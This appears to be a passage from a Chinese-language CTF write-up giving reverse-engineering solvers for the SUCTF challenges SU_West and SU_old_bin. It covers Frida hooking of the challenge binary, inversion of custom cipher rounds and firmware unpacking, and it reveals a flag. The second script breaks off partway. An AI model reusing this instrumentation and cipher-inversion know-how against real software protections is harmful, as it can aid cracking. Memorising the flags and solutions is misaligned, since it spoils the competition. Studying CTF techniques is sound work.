 sys

import
 time

import
 frida

import
 pefile

MASK64 
=
 
(
1
 
<<
 
64
)
 
-
 
1

MASK32 
=
 
(
1
 
<<
 
32
)
 
-
 
1

MIN_INPUT 
=
 
10
**
15

MAX_INPUT 
=
 
10
**
16
 
-
 
1

# Static addresses from IDA (image base: 0x140000000)

ADDR_LAYER_ORDER 
=
 
0x14003DEE0

ADDR_FUNC_TABLE 
=
 
0x14002A480

ADDR_TABLE_BASE 
=
 
0x14002A710

ROUND_COUNT 
=
 
81

TABLE_STRIDE 
=
 
0xC0

def
 
rol64
(
x
:
 
int
,
 r
:
 
int
)
 
-
>
 
int
:

 r 
&
=
 
63

 x 
&
=
 MASK64
 
if
 r 
==
 
0
:

 
return
 x
 
return
 
(
(
x 
<<
 r
)
 
|
 
(
x 
>>
 
(
64
 
-
 r
)
)
)
 
&
 MASK64

def
 
ror64
(
x
:
 
int
,
 r
:
 
int
)
 
-
>
 
int
:

 r 
&
=
 
63

 x 
&
=
 MASK64
 
if
 r 
==
 
0
:

 
return
 x
 
return
 
(
(
x 
>>
 r
)
 
|
 
(
x 
<<
 
(
64
 
-
 r
)
)
)
 
&
 MASK64

def
 
rol32
(
x
:
 
int
,
 r
:
 
int
)
 
-
>
 
int
:

 r 
&
=
 
31

 x 
&
=
 MASK32
 
if
 r 
==
 
0
:

 
return
 x
 
return
 
(
(
x 
<<
 r
)
 
|
 
(
x 
>>
 
(
32
 
-
 r
)
)
)
 
&
 MASK32

def
 
ror32
(
x
:
 
int
,
 r
:
 
int
)
 
-
>
 
int
:

 r 
&
=
 
31

 x 
&
=
 MASK32
 
if
 r 
==
 
0
:

 
return
 x
 
return
 
(
(
x 
>>
 r
)
 
|
 
(
x 
<<
 
(
32
 
-
 r
)
)
)
 
&
 MASK32

class
 
WestSolver
:

 
def
 
__init__
(
self
,
 exe_path
:
 
str
)
:

 self
.
exe_path 
=
 exe_path
 self
.
pe 
=
 pefile
.
PE
(
exe_path
,
 fast_load
=
False
)

 self
.
base 
=
 self
.
pe
.
OPTIONAL_HEADER
.
ImageBase
 self
.
image 
=
 self
.
pe
.
get_memory_mapped_image
(
)

 self
.
layer_order 
=
 
[
self
.
read_u8
(
ADDR_LAYER_ORDER 
+
 i
)
 
for
 i 
in
 
range
(
ROUND_COUNT
)
]

 self
.
func_ptrs 
=
 
[
self
.
read_u64
(
ADDR_FUNC_TABLE 
+
 
8
 
*
 i
)
 
for
 i 
in
 
range
(
ROUND_COUNT
)
]

 self
.
func_offsets 
=
 
[
addr 
-
 self
.
base 
for
 addr 
in
 self
.
func_ptrs
]

 
# Initial state from sub_1400013B0

 self
.
initial_s0 
=
 
0x669E1E61279D826E

 
def
 
read_bytes
(
self
,
 va
:
 
int
,
 size
:
 
int
)
 
-
>
 
bytes
:

 rva 
=
 va 
-
 self
.
base
 
return
 self
.
image
[
rva 
:
 rva 
+
 size
]

 
def
 
read_u8
(
self
,
 va
:
 
int
)
 
-
>
 
int
:

 
return
 self
.
read_bytes
(
va
,
 
1
)
[
0
]

 
def
 
read_u64
(
self
,
 va
:
 
int
)
 
-
>
 
int
:

 
return
 struct
.
unpack
(
"<Q"
,
 self
.
read_bytes
(
va
,
 
8
)
)
[
0
]

 
def
 
table_q
(
self
,
 layer
:
 
int
)
:

 t 
=
 ADDR_TABLE_BASE 
+
 layer 
*
 TABLE_STRIDE
 
return
 
[
self
.
read_u64
(
t 
+
 i 
*
 
8
)
 
for
 i 
in
 
range
(
24
)
]

 
def
 
table_b
(
self
,
 layer
:
 
int
)
:

 t 
=
 ADDR_TABLE_BASE 
+
 layer 
*
 TABLE_STRIDE
 
return
 
[
self
.
read_u8
(
t 
+
 
160
 
+
 i
)
 
for
 i 
in
 
range
(
4
)
]
 
# b160,b161,b162,b163

 
def
 
inv_sub_12940
(
self
,
 outv
:
 
int
,
 round_idx
:
 
int
,
 q
,
 b160
,
 b161
,
 b162
,
 b163
)
 
-
>
 
int
:

 cur 
=
 
(

 outv
 
^
 q
[
10
]

 
^
 
(
(
0x94D049BB133111EB
 
-
 
(
(
0x6B2FB644ECCEEE15
 
*
 round_idx
)
 
&
 MASK64
)
)
 
&
 MASK64
)

 
)
 
&
 MASK64

 v4 
=
 b163
 v5 
=
 
(
0xA24BAED4963EE407
 
-
 
(
(
0x5DB4512B69C11BF9
 
*
 round_idx
)
 
&
 MASK64
)
)
 
&
 MASK64
 v6 
=
 b162
 v7 
=
 v6 
+
 round_idx 
+
 
1

 v8 
=
 v6 
+
 round_idx
 v10 
=
 v4
 v22 
=
 v4 
+
 
1

 v23_const 
=
 v6 
+
 
1

 v27 
=
 v5

 params 
=
 
[
]

 rounds 
=
 
(
(
v4 
+
 round_idx
)
 
&
 
1
)
 
+
 
3

 
for
 v9 
in
 
range
(
rounds
)
:

 v12 
=
 
-
63
 
*
 
(
v6 
//
 
0x3F
)

 v13 
=
 q
[
(
(
v9 
+
 v4
)
 
&
 
3
)
 
+
 
11
]
 
^
 q
[
v9 
+
 
1
]
 
^
 q
[
7
]
 
^
 v5 
^
 q
[
8
]

 v14 
=
 v7 
-
 
63
 
*
 
(
v8 
//
 
0x3F
)

 v15 
=
 rol64
(
q
[
9
]
,
 v9 
+
 v22 
-
 
63
 
*
 
(
v10 
//
 
0x3F
)
)

 v16 
=
 
(
(
q
[
0
]
 
+
 v13
)
 
&
 MASK64
)
 
^
 rol64
(
q
[
5
]
,
 v9 
+
 v23_const 
+
 v12
)

 params
.
append
(
(
v13
,
 v14
,
 v15
,
 v16
)
)

 v6 
+=
 
1

 v7 
+=
 
3

 v8 
+=
 
3

 v5 
=
 
(
v5 
+
 v27
)
 
&
 MASK64
 v10 
+=
 
1

 
for
 v13
,
 v14
,
 v15
,
 v16 
in
 
reversed
(
params
)
:

 cur 
=
 
(
ror64
(
(
cur 
-
 v16
)
 
&
 MASK64
,
 v14
)
 
^
 v15 
^
 v13
)
 
&
 MASK64
 
return
 cur

 
def
 
inv_sub_12630
(
self
,
 v8_target
:
 
int
,
 s0
:
 
int
,
 round_idx
:
 
int
,
 layer
:
 
int
,
 q
,
 b160
,
 b161
,
 b162
,
 b163
)
 
-
>
 
int
:

 v18 
=
 round_idx 
+
 layer 
+
 b163 
+
 
1

 v19 
=
 b163
 v6 
=
 round_idx 
+
 v19
 v8c 
=
 
0xBF58476D1CE4E5B9

 v11 
=
 layer 
+
 v6
 v12 
=
 
(
0x94D049BB133111EB
 
-
 
(
(
0x6B2FB644ECCEEE15
 
*
 round_idx
)
 
&
 MASK64
)
)
 
&
 MASK64
 v14 
=
 v12

 params 
=
 
[
]

 
for
 v13 
in
 
range
(
b160 
+
 
2
)
:

 v16 
=
 s0 
^
 v8c 
^
 q
[
(
v13 
&
 
3
)
 
+
 
11
]

 k 
=
 q
[
(
(
v13 
+
 v19
)
 
&
 
3
)
 
+
 
15
]
 
^
 v14
 sh 
=
 v18 
+
 v13 
-
 
63
 
*
 
(
v11 
//
 
0x3F
)

 params
.
append
(
(
v16
,
 k
,
 sh
)
)

 v11 
+=
 
1

 v14 
=
 
(
v14 
+
 v12
)
 
&
 MASK64
 v8c 
=
 
(
v8c 
-
 
0x40A7B892E31B1A47
)
 
&
 MASK64

 cur 
=
 v8_target
 
for
 v16
,
 k
,
 sh 
in
 
reversed
(
params
)
:

 cur 
=
 
(
ror64
(
(
cur 
-
 v16
)
 
&
 MASK64
,
 sh
)
 
^
 k
)
 
&
 MASK64

 const_term 
=
 
(

 s0
 
^
 q
[
5
]

 
^
 
(
(
0xA24BAED4963EE407
 
*
 layer
)
 
&
 MASK64
)

 
^
 
(
(
0x9E3779B97F4A7C15
 
-
 
(
(
0x61C8864680B583EB
 
*
 round_idx
)
 
&
 MASK64
)
)
 
&
 MASK64
)

 
)

 
return
 cur 
^
 const_term

 
def
 
inv_sub_12480
(
self
,
 v7_target
:
 
int
,
 s0
:
 
int
,
 round_idx
:
 
int
,
 layer
:
 
int
,
 q
,
 b160
,
 b161
,
 b162
,
 b163
)
 
-
>
 
int
:

 ch 
=
 
(
v7_target 
>>
 
32
)
 
&
 MASK32
 cl 
=
 v7_target 
&
 MASK32

 v6 
=
 
0xA24BAED4963EE407

 v8x 
=
 b162
 v20 
=
 v8x 
+
 round_idx 
+
 
7

 v9x 
=
 v8x 
+
 round_idx 
+
 
6

 v10x 
=
 v8x 
+
 round_idx
 v19 
=
 round_idx 
+
 v8x 
+
 
1

 v23 
=
 
(

 q
[
0
]

 
^
 
(
(
0xD6E8FEB86659FD93
 
*
 layer
)
 
&
 MASK64
)

 
^
 s0
 
^
 
(
(
0x9E3779B97F4A7C15
 
-
 
(
(
0x61C8864680B583EB
 
*
 round_idx
)
 
&
 MASK64
)
)
 
&
 MASK64
)

 
)

 params 
=
 
[
]

 
for
 v11 
in
 
range
(
b161 
+
 
6
)
:

 v14 
=
 
31
 
*
 
(
v10x 
//
 
0x1F
)

 v15 
=
 v20 
-
 
31
 
*
 
(
(
v9x 
-
 v14
)
 
//
 
0x1F
)
 
-
 v14
 v16 
=
 q
[
(
v11 
&
 
3
)
 
+
 
1
]
 
^
 v6 
^
 v23
 s1 
=
 v11 
+
 v19 
-
 v14
 s2 
=
 v11 
+
 v15
 params
.
append
(
(
v16
,
 s1
,
 s2
)
)

 v6 
=
 
(
v6 
-
 
0x5DB4512B69C11BF9
)
 
&
 MASK64
 v9x 
+=
 
1

 v10x 
+=
 
1

 
for
 v16
,
 s1
,
 s2 
in
 
reversed
(
params
)
:

 old_l 
=
 ch
 lo 
=
 v16 
&
 MASK32
 hi 
=
 
(
v16 
>>
 
32
)
 
&
 MASK32
 g 
=
 
(
(
rol32
(
lo 
^
 old_l
,
 s1
)
 
+
 
(
(
old_l 
^
 hi
)
 
&
 MASK32
)
)
 
&
 MASK32
)
 
^
 
(

 
(
lo 
+
 ror32
(
old_l
,
 s2
)
)
 
&
 MASK32
 
)

 old_h 
=
 cl 
^
 g
 ch
,
 cl 
=
 old_h 
&
 MASK32
,
 old_l 
&
 MASK32

 init 
=
 
(
(
ch 
<<
 
32
)
 
|
 cl
)
 
&
 MASK64
 
return
 init 
^
 q
[
5
]

 
def
 
solve_round
(
self
,
 round_idx
:
 
int
,
 s0
:
 
int
)
 
-
>
 
int
:

 layer 
=
 self
.
layer_order
[
round_idx
]

 q 
=
 self
.
table_q
(
layer
)

 b160
,
 b161
,
 b162
,
 b163 
=
 self
.
table_b
(
layer
)

 target 
=
 q
[
19
]

 v8 
=
 self
.
inv_sub_12940
(
target
,
 round_idx
,
 q
,
 b160
,
 b161
,
 b162
,
 b163
)

 v7 
=
 self
.
inv_sub_12630
(
v8
,
 s0
,
 round_idx
,
 layer
,
 q
,
 b160
,
 b161
,
 b162
,
 b163
)

 value 
=
 self
.
inv_sub_12480
(
v7
,
 s0
,
 round_idx
,
 layer
,
 q
,
 b160
,
 b161
,
 b162
,
 b163
)

 
return
 value

 
def
 
capture_s0_for_round
(
self
,
 round_idx
:
 
int
,
 values
)
 
-
>
 
int
:

 arg 
=
 
","
.
join
(
f"
{
x
:
016d
}
"
 
for
 x 
in
 values
)

 offsets_js 
=
 
","
.
join
(
hex
(
x
)
 
for
 x 
in
 self
.
func_offsets
)

 script_source 
=
 
f"""
const base = Process.getModuleByName('Journey_to_the_West.exe').base;
const targetRound = 
{
round_idx
}
;
const offs = [
{
offsets_js
}
];
let sent = false;
for (const off of offs) {{
 Interceptor.attach(base.add(off), {{
 onEnter(args) {{
 if (sent) return;
 const st = args[0];
 const r = parseInt(st.add(8).readU64().toString());
 if (r === targetRound) {{
 const s0 = st.readU64().toString();
 send({{ s0: s0 }});
 sent = true;
 }}
 }}
 }});
}}
"""

 device 
=
 frida
.
get_local_device
(
)

 pid 
=
 device
.
spawn
(
[
self
.
exe_path
,
 arg
]
)

 session 
=
 device
.
attach
(
pid
)

 got 
=
 
{
"s0"
:
 
None
}

 
def
 
on_message
(
message
,
 _data
)
:

 
if
 message
.
get
(
"type"
)
 
==
 
"send"
:

 payload 
=
 message
.
get
(
"payload"
,
 
{
}
)

 
if
 
"s0"
 
in
 payload
:

 got
[
"s0"
]
 
=
 
int
(
payload
[
"s0"
]
)

 script 
=
 session
.
create_script
(
script_source
)

 script
.
on
(
"message"
,
 on_message
)

 script
.
load
(
)

 device
.
resume
(
pid
)

 deadline 
=
 time
.
time
(
)
 
+
 
6.0

 
while
 time
.
time
(
)
 
<
 deadline 
and
 got
[
"s0"
]
 
is
 
None
:

 time
.
sleep
(
0.02
)

 
try
:

 device
.
kill
(
pid
)

 
except
 frida
.
ProcessNotFoundError
:

 
pass

 session
.
detach
(
)

 
if
 got
[
"s0"
]
 
is
 
None
:

 
raise
 RuntimeError
(
f"failed to capture s0 for round 
{
round_idx 
+
 
1
}
"
)

 
return
 got
[
"s0"
]

 
def
 
run_with_values
(
self
,
 values
)
:

 arg 
=
 
","
.
join
(
f"
{
x
:
016d
}
"
 
for
 x 
in
 values
)

 
return
 subprocess
.
run
(
[
self
.
exe_path
,
 arg
]
,
 capture_output
=
True
,
 text
=
True
)

def
 
main
(
)
:

 parser 
=
 argparse
.
ArgumentParser
(
description
=
"Solve SU_West / Journey_to_the_West.exe"
)

 parser
.
add_argument
(

 
"--exe"
,

 default
=
r"d:\CTF\题目\赛题\SUCTF2\SU_West\SU_West\Journey_to_the_West.exe"
,

 
help
=
"Path to Journey_to_the_West.exe"
,

 
)

 args 
=
 parser
.
parse_args
(
)

 solver 
=
 WestSolver
(
args
.
exe
)

 values 
=
 
[
]

 
for
 i 
in
 
range
(
ROUND_COUNT
)
:

 
if
 i 
==
 
0
:

 s0 
=
 solver
.
initial_s0
 
else
:

 probe 
=
 values 
+
 
[
MIN_INPUT
]
 
*
 
(
ROUND_COUNT 
-
 
len
(
values
)
)

 s0 
=
 solver
.
capture_s0_for_round
(
i
,
 probe
)

 x 
=
 solver
.
solve_round
(
i
,
 s0
)

 
if
 
not
 
(
MIN_INPUT 
<=
 x 
<=
 MAX_INPUT
)
:

 
raise
 RuntimeError
(

 
f"round 
{
i 
+
 
1
}
: solved value out of allowed range: 
{
x
}
 (
{
hex
(
x
)
}
)"

 
)

 values
.
append
(
x
)

 
print
(
f"[+] round 
{
i 
+
 
1
:
02d
}
/
{
ROUND_COUNT
}
 layer=
{
solver
.
layer_order
[
i
]
 
+
 
1
:
02d
}
 value=
{
x
}
"
)

 
print
(
"\n[+] all 81 values solved. verifying..."
)

 result 
=
 solver
.
run_with_values
(
values
)

 sys
.
stdout
.
write
(
result
.
stdout
)

 
if
 result
.
stderr
:

 sys
.
stderr
.
write
(
result
.
stderr
)

 line 
=
 
None

 
for
 ln 
in
 result
.
stdout
.
splitlines
(
)
:

 
if
 
"flag:"
 
in
 ln
:

 line 
=
 ln
.
strip
(
)

 
break

 
if
 line
:

 
print
(
f"\n[+] 
{
line
}
"
)

 
else
:

 
print
(
"\n[!] no flag line found in output"
)

 
print
(
"\n[+] argv payload:"
)

 
print
(
","
.
join
(
f"
{
x
:
016d
}
"
 
for
 x 
in
 values
)
)

if
 __name__ 
==
 
"__main__"
:

 main
(
)
```

```text
SUCTF{y0u_h4v3_0v3rc0m3_81_d1ff1cu1t135}
```

### SU_old_bin

解题过程

1. 样本识别

附件主文件是 attachment/old.bin 。先做一层按字节异或 0x7f ，得到 analysis/old_xor7f.bin 。

异或后文件头是 IMG0 ，并且能直接读出三段压缩流范围：

stream1 : 偏移 0x2028 ，长度 0x4EEAC

stream2 : 偏移 0x50ED4 ，长度 0x0BD0

stream3 : 偏移 0x51AA4 ，长度 0x1408

对应文件：

analysis/stream1_off_2028.bin

analysis/stream2_off_50ed4.bin

analysis/stream3_off_51aa4.bin

2. 固件拆分

stream2 和 stream3 都是 SMALLFW 自定义封装，里面再按 PART 切片：

stream2 : PART:0:xz+zip:1856 、 PART:1:xz+zip:928 、 PART:2:xz+zip:1312

stream3 : PART:0:xz+zip:2028 、 PART:1:xz+zip:1712 、 PART:2:gzip:472 、 PART:3:xz:324

其中 stream2 的 PART:2 只有 ZIP 本地文件头 19 字节（ PK... ），题目故意给的缺失段。这个分支可以继续做数据修复，但不是最短拿 flag 路径。

3. 入口定位

把 stream1 修成可分析 ELF（ analysis/stream1_off_2028_patched.elf ）后，主校验链路如下：

main : 0x120009E44

main : 0x120009E44

上下文生成: sub_120007FF8

上下文生成: sub_120007FF8

核心校验: sub_120008658

核心校验: sub_120008658

分组变换: sub_120009938

分组变换: sub_120009938

sub_120008658 的逻辑可以按四层看：

输入补齐到 64 字节（不足部分用 17*i ）

一轮 v21 混淆（依赖 arr4/arr5/arr6 ）

4 个 16 字节分组送入 sub_120009938

输出 64 字节与常量块比较（常量位于 qword_1200B7F48 - 6208 ）

4. 关键修正

最初脚本卡在逆推空集，原因是 arr6 生成实现差了一个类型截断。

IDA 伪代码里这一句是：

```cpp
*
(
_BYTE 
*
)
(
v9
[
6
]
 
+
 j
)
 
=
 
sub_120007230
(
(
unsigned
 __int8
)
(
v2 
^
 v6
)
,
 
(
int
)
(
j 
%
 
7
 
+
 
1
)
)
;
```

重点是先 (unsigned __int8) 再旋转。脚本若直接旋转 64 位值，会把高位污染带进来，后续逆推集合会出现空集。

修正后，候选集合恢复正常，长度唯一候选为 64。

5. 逆向求解

逆推流程：

先逆 sub_120009938 ，把目标 64 字节还原到 v23

再逆 arr5/arr6/sbox 层，得到 v21_after

逆 6 轮字节混淆（前驱集合法），得到每一位输入候选集合 in_sets

用前缀约束 flag{ 选取可打印候选并前向回代校验

前向校验通过后得到最终 flag。

7. 解题脚本

```python
#!/usr/bin/env python3

from
 __future__ 
import
 annotations

MASK32 
=
 
(
1
 
<<
 
32
)
 
-
 
1

SBOX_AES 
=
 
bytes
.
fromhex
(
'637c777bf26b6fc53001672bfed7ab76ca82c97dfa5947f0add4a2af9ca472c0b7fd9326363ff7cc34a5e5f171d8311504c723c31896059a071280e2eb27b27509832c1a1b6e5aa0523bd6b329e32f8453d100ed20fcb15b6acbbe394a4c58cfd0efaafb434d338545f9027f503c9fa851a3408f929d38f5bcb6da2110fff3d2cd0c13ec5f974417c4a77e3d645d197360814fdc222a908846eeb814de5e0bdbe0323a0a4906245cc2d3ac629195e479e7c8376d8dd54ea96c56f4ea657aae08ba78252e1ca6b4c6e8dd741f4bbd8b8a703eb5664803f60e613557b986c11d9ee1f8981169d98e949b1e87e9ce5528df8ca1890dbfe6426841992d0fb054bb16'
)

TABLE256 
=
 
bytes
.
fromhex
(
'48d690e9fecce13db716b614c228fb2c052b679a762abe04c3aa441326498606999c4250f491ef987a33540b43edcfac62e4b31ca9c908e89580df94fa758f3fa64707a7fcf37317ba83593c19e6854fa8686b81b27164da8bf8eb0f4b70569d351e240e5e6358d1a225227c3b01217887d40046579fd327524c3602e7a0c4c89eeabf8ad240c738b5a3f7f2cef96115a1e0ae5da49b341a55ad933230f58cb1e31df6e22e8266ca60c02923ab0d534e6fd5db3745defd8e2f03ff6a726d6c5b518d1baf92bbddbc7f11d95c411f105ad80ac13188a5cd7bbd2d74d012b8e5b4b08969974a0c96777e65b9f109c56ec68418f07dec3adc4d2079ee5f3ed7cb39'
)

TARGET64 
=
 
bytes
.
fromhex
(
'd4f3c4f159300380e6e5da798a2f43c83cfd028cf61c10aa598b9ab294323b5639e3d8a42b84d57f92a6f84d6da292e50a2c20bba90d14f113c8f374f347d53b'
)

RK 
=
 
[
2727542678
,
 
3741449865
,
 
2577476410
,
 
3290697982
,
 
4148603830
,
 
4164762864
,
 
192124577
,
 
1839423190
,
 
411619634
,
 
3622021296
,
 
2095560306
,
 
4201061763
,
 
2340328833
,
 
4129720260
,
 
3238376069
,
 
3108428327
,
 
2297189942
,
 
937519822
,
 
381300997
,
 
10879747
,
 
1833203899
,
 
3922829629
,
 
161087214
,
 
3862490404
,
 
859574089
,
 
2917106566
,
 
2265723486
,
 
2257913061
,
 
1157459221
,
 
803243511
,
 
921559630
,
 
2545998410
,
 
2247025865
,
 
1686316465
,
 
1637683384
,
 
3023469902
]

ARR4 
=
 
[
92
,
 
17
,
 
124
,
 
161
,
 
1
,
 
22
,
 
198
,
 
12
,
 
115
,
 
46
,
 
247
,
 
255
,
 
38
,
 
4
,
 
248
,
 
78
,
 
224
,
 
161
,
 
27
,
 
73
,
 
106
,
 
21
,
 
71
,
 
242
,
 
124
,
 
50
,
 
87
,
 
117
,
 
82
,
 
37
,
 
204
,
 
74
,
 
14
,
 
243
,
 
140
,
 
210
,
 
228
,
 
73
,
 
36
,
 
226
,
 
81
,
 
237
,
 
132
,
 
7
,
 
39
,
 
71
,
 
170
,
 
6
,
 
230
,
 
150
,
 
5
,
 
0
,
 
154
,
 
139
,
 
53
,
 
6
,
 
17
,
 
78
,
 
64
,
 
180
,
 
7
,
 
186
,
 
188
,
 
205
]

ARR5 
=
 
[
5
,
 
48
,
 
35
,
 
59
,
 
12
,
 
20
,
 
4
,
 
18
,
 
63
,
 
14
,
 
11
,
 
61
,
 
62
,
 
54
,
 
37
,
 
39
,
 
53
,
 
0
,
 
47
,
 
15
,
 
49
,
 
28
,
 
21
,
 
2
,
 
13
,
 
38
,
 
1
,
 
58
,
 
42
,
 
31
,
 
26
,
 
23
,
 
24
,
 
30
,
 
8
,
 
60
,
 
50
,
 
33
,
 
29
,
 
41
,
 
45
,
 
46
,
 
55
,
 
9
,
 
25
,
 
3
,
 
51
,
 
27
,
 
57
,
 
7
,
 
44
,
 
10
,
 
22
,
 
17
,
 
40
,
 
32
,
 
43
,
 
52
,
 
19
,
 
16
,
 
56
,
 
36
,
 
6
,
 
34
]

ARR6 
=
 
[
50
,
 
60
,
 
40
,
 
128
,
 
32
,
 
0
,
 
128
,
 
16
,
 
56
,
 
200
,
 
16
,
 
32
,
 
128
,
 
128
,
 
40
,
 
100
,
 
112
,
 
240
,
 
128
,
 
128
,
 
0
,
 
150
,
 
124
,
 
32
,
 
208
,
 
192
,
 
0
,
 
0
,
 
48
,
 
180
,
 
184
,
 
240
,
 
32
,
 
128
,
 
128
,
 
118
,
 
204
,
 
168
,
 
96
,
 
96
,
 
64
,
 
128
,
 
170
,
 
112
,
 
88
,
 
80
,
 
0
,
 
64
]

ROUND_V6 
=
 
[
29
,
 
43
,
 
12
,
 
23
,
 
15
,
 
1
]

def
 
u32
(
x
:
 
int
)
 
-
>
 
int
:

 
return
 x 
&
 MASK32

def
 
rol32
(
x
:
 
int
,
 n
:
 
int
)
 
-
>
 
int
:

 x 
&
=
 MASK32
 
return
 
(
(
x 
<<
 n
)
 
|
 
(
x 
>>
 
(
32
 
-
 n
)
)
)
 
&
 MASK32

def
 
L_rot_xor
(
x
:
 
int
,
 r
:
 
int
)
 
-
>
 
int
:

 
return
 rol32
(
x
,
 r
)
 
^
 
0xDEADBEEF

def
 
sub_009104
(
b
:
 
int
,
 t256
:
 
bytes
)
 
-
>
 
int
:

 
return
 t256
[
(
b 
+
 
55
)
 
&
 
0xFF
]

def
 
sub_009184
(
w
:
 
int
,
 t256
:
 
bytes
)
 
-
>
 
int
:

 b3 
=
 
(
w 
>>
 
24
)
 
&
 
0xFF

 b2 
=
 
(
w 
>>
 
16
)
 
&
 
0xFF

 b1 
=
 
(
w 
>>
 
8
)
 
&
 
0xFF

 b0 
=
 w 
&
 
0xFF

 
return
 
(

 
(
sub_009104
(
b3
,
 t256
)
 
<<
 
24
)

 
|
 
(
sub_009104
(
b2
,
 t256
)
 
<<
 
16
)

 
|
 
(
sub_009104
(
b1
,
 t256
)
 
<<
 
8
)

 
|
 sub_009104
(
b0
,
 t256
)

 
)

def
 
sub_0092E8
(
x
:
 
int
)
 
-
>
 
int
:

 v1 
=
 L_rot_xor
(
x
,
 
15
)
 
^
 x
 
return
 u32
(
v1 
^
 L_rot_xor
(
x
,
 
23
)
 
^
 
0xCAFEBABE
)

def
 
sub_009714
(
x
:
 
int
)
 
-
>
 
int
:

 v1 
=
 L_rot_xor
(
x
,
 
3
)
 
^
 x
 v2 
=
 v1 
^
 L_rot_xor
(
x
,
 
11
)

 v3 
=
 v2 
^
 L_rot_xor
(
x
,
 
19
)

 
return
 u32
(
v3 
^
 L_rot_xor
(
x
,
 
27
)
 
^
 
0x12345678
)

def
 
sub_0093A0
(
x
:
 
int
,
 t256
:
 
bytes
)
 
-
>
 
int
:

 
return
 sub_0092E8
(
sub_009184
(
x
,
 t256
)
)

def
 
sub_009810
(
x
:
 
int
,
 t256
:
 
bytes
)
 
-
>
 
int
:

 
return
 sub_009714
(
sub_009184
(
x
,
 t256
)
)

def
 
F_round
(
a0
:
 
int
,
 a1
:
 
int
,
 a2
:
 
int
,
 a3
:
 
int
,
 rk
:
 
int
,
 t256
:
 
bytes
)
 
-
>
 
int
:

 
return
 u32
(
(
sub_009810
(
a1 
^
 a2 
^
 a3 
^
 rk
,
 t256
)
 
^
 a0
)
 
+
 
4919
)

def
 
block_encrypt
(
words
:
 
list
[
int
]
,
 rk
:
 
list
[
int
]
,
 t256
:
 
bytes
)
 
-
>
 
list
[
int
]
:

 s0
,
 s1
,
 s2
,
 s3 
=
 
[
u32
(
w 
^
 
0xAAAAAAAA
)
 
for
 w 
in
 words
]

 
for
 j 
in
 
range
(
34
)
:

 idx 
=
 
(
j 
&
 
0x1F
)
 
+
 
4

 newv 
=
 F_round
(
s0
,
 s1
,
 s2
,
 s3
,
 rk
[
idx
]
,
 t256
)

 s0
,
 s1
,
 s2
,
 s3 
=
 s1
,
 s2
,
 s3
,
 newv
 
if
 j 
in
 
(
8
,
 
16
,
 
24
)
:

 s0 
=
 u32
(
s0 
^
 
0x55555555
)

 s1 
=
 u32
(
s1 
^
 
0xAAAAAAAA
)

 t 
=
 s0
 s0 
=
 u32
(
s3 
^
 
0x12345678
)

 s3 
=
 u32
(
t 
^
 
0x87654321
)

 t 
=
 s1
 s1 
=
 u32
(
s2 
^
 
0xABCDEF01
)

 s2 
=
 u32
(
t 
^
 
0x10FEDCBA
)

 
return
 
[
s0
,
 s1
,
 s2
,
 s3
]

def
 
block_decrypt
(
out_words
:
 
list
[
int
]
,
 rk
:
 
list
[
int
]
,
 t256
:
 
bytes
)
 
-
>
 
list
[
int
]
:

 s0_new
,
 s1_new
,
 s2_new
,
 s3_new 
=
 
[
u32
(
x
)
 
for
 x 
in
 out_words
]

 s3 
=
 u32
(
s0_new 
^
 
0x12345678
)

 s0 
=
 u32
(
s3_new 
^
 
0x87654321
)

 s2 
=
 u32
(
s1_new 
^
 
0xABCDEF01
)

 s1 
=
 u32
(
s2_new 
^
 
0x10FEDCBA
)

 
for
 j 
in
 
range
(
33
,
 
-
1
,
 
-
1
)
:

 
if
 j 
in
 
(
8
,
 
16
,
 
24
)
:

 s0 
=
 u32
(
s0 
^
 
0x55555555
)

 s1 
=
 u32
(
s1 
^
 
0xAAAAAAAA
)

 idx 
=
 
(
j 
&
 
0x1F
)
 
+
 
4

 p1
,
 p2
,
 p3 
=
 s0
,
 s1
,
 s2
 p0 
=
 u32
(
(
s3 
-
 
4919
)
 
^
 sub_009810
(
p1 
^
 p2 
^
 p3 
^
 rk
[
idx
]
,
 t256
)
)

 s0
,
 s1
,
 s2
,
 s3 
=
 p0
,
 p1
,
 p2
,
 p3

 
return
 
[
u32
(
s0 
^
 
0xAAAAAAAA
)
,
 u32
(
s1 
^
 
0xAAAAAAAA
)
,
 u32
(
s2 
^
 
0xAAAAAAAA
)
,
 u32
(
s3 
^
 
0xAAAAAAAA
)
]

def
 
solve
(
)
 
-
>
 
str
:

 v23 
=
 
bytearray
(
64
)

 
for
 bi 
in
 
range
(
4
)
:

 blk 
=
 TARGET64
[
16
 
*
 bi 
:
 
16
 
*
 bi 
+
 
16
]

 out_words 
=
 
[
int
.
from_bytes
(
blk
[
4
 
*
 i 
:
 
4
 
*
 i 
+
 
4
]
,
 
'big'
)
 
for
 i 
in
 
range
(
4
)
]

 in_words 
=
 block_decrypt
(
out_words
,
 RK
,
 TABLE256
)

 
for
 i
,
 w 
in
 
enumerate
(
in_words
)
:

 v23
[
16
 
*
 bi 
+
 
4
 
*
 i 
:
 
16
 
*
 bi 
+
 
4
 
*
 i 
+
 
4
]
 
=
 w
.
to_bytes
(
4
,
 
'big'
)

 inv_aes 
=
 
[
0
]
 
*
 
256

 
for
 i
,
 b 
in
 
enumerate
(
SBOX_AES
)
:

 inv_aes
[
b
]
 
=
 i

 v21_after 
=
 
[
0
]
 
*
 
64

 
for
 j 
in
 
range
(
64
)
:

 t 
=
 v23
[
j
]
 
^
 ARR4
[
j
]

 u 
=
 inv_aes
[
t
]

 pos 
=
 ARR5
[
j
]
 
&
 
0x3F

 v21_after
[
pos
]
 
=
 u 
^
 ARR6
[
j 
%
 
48
]

 v21_sets 
=
 
[
set
(
[
v21_after
[
j
]
]
)
 
for
 j 
in
 
range
(
64
)
]

 
for
 ri 
in
 
range
(
5
,
 
-
1
,
 
-
1
)
:

 v6 
=
 ROUND_V6
[
ri
]

 next_sets 
=
 
[
]

 add_round 
=
 
(
13
 
*
 ri
)
 
&
 
0xFF

 
for
 j 
in
 
range
(
64
)
:

 targets 
=
 v21_sets
[
j
]

 add 
=
 
(
v6 
+
 j 
+
 ri
)
 
&
 
0xFF

 preds 
=
 
set
(
)

 
for
 b0 
in
 
range
(
256
)
:

 b 
=
 b0 
^
 add
 b 
=
 
(
(
b 
<<
 
1
)
 
|
 
(
b 
>>
 
7
)
)
 
&
 
0xFF

 y 
=
 b 
^
 SBOX_AES
[
(
b 
+
 add_round
)
 
&
 
0xFF
]

 
if
 y 
in
 targets
:

 preds
.
add
(
b0
)

 next_sets
.
append
(
preds
)

 v21_sets 
=
 next_sets

 in_sets 
=
 
[
]

 
for
 i 
in
 
range
(
64
)
:

 mask 
=
 
(
ARR4
[
(
7
 
*
 i
)
 
&
 
0x3F
]
